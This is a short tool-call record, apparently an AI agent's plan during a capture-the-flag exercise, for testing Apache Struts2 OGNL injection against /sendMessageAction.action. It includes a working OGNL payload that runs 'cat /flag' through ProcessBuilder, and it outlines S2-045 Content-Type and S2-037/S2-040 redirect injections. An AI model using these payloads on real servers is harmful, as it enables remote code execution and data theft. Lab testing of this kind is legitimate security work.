# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 对Struts2目标并行测试多种OGNL注入向量

## Params

```json
{"@action":"tool_compose","human_readable_thought":"对Struts2目标并行测试多种OGNL注入向量","identifier":"struts2_ognl_exploit","next_movements":[{"id":"struts2_ognl_test","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"s2_param_ognl\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /sendMessageAction.action，message参数注入OGNL表达式 %{new java.lang.ProcessBuilder({\\\"cat\\\",\\\"/flag\\\"}).start()}，观察响应是否包含flag或异常信息\",\"depends_on\":[]},{\"call_id\":\"s2_content_type\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /sendMessageAction.action，Content-Type头注入S2-045 OGNL表达式，尝试执行cat /flag命令读取flag\",\"depends_on\":[]},{\"call_id\":\"s2_redirect\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /sendMessageAction.action，注入redirect参数测试S2-037/S2-040 OGNL表达式求值\",\"depends_on\":[]}]"}
```

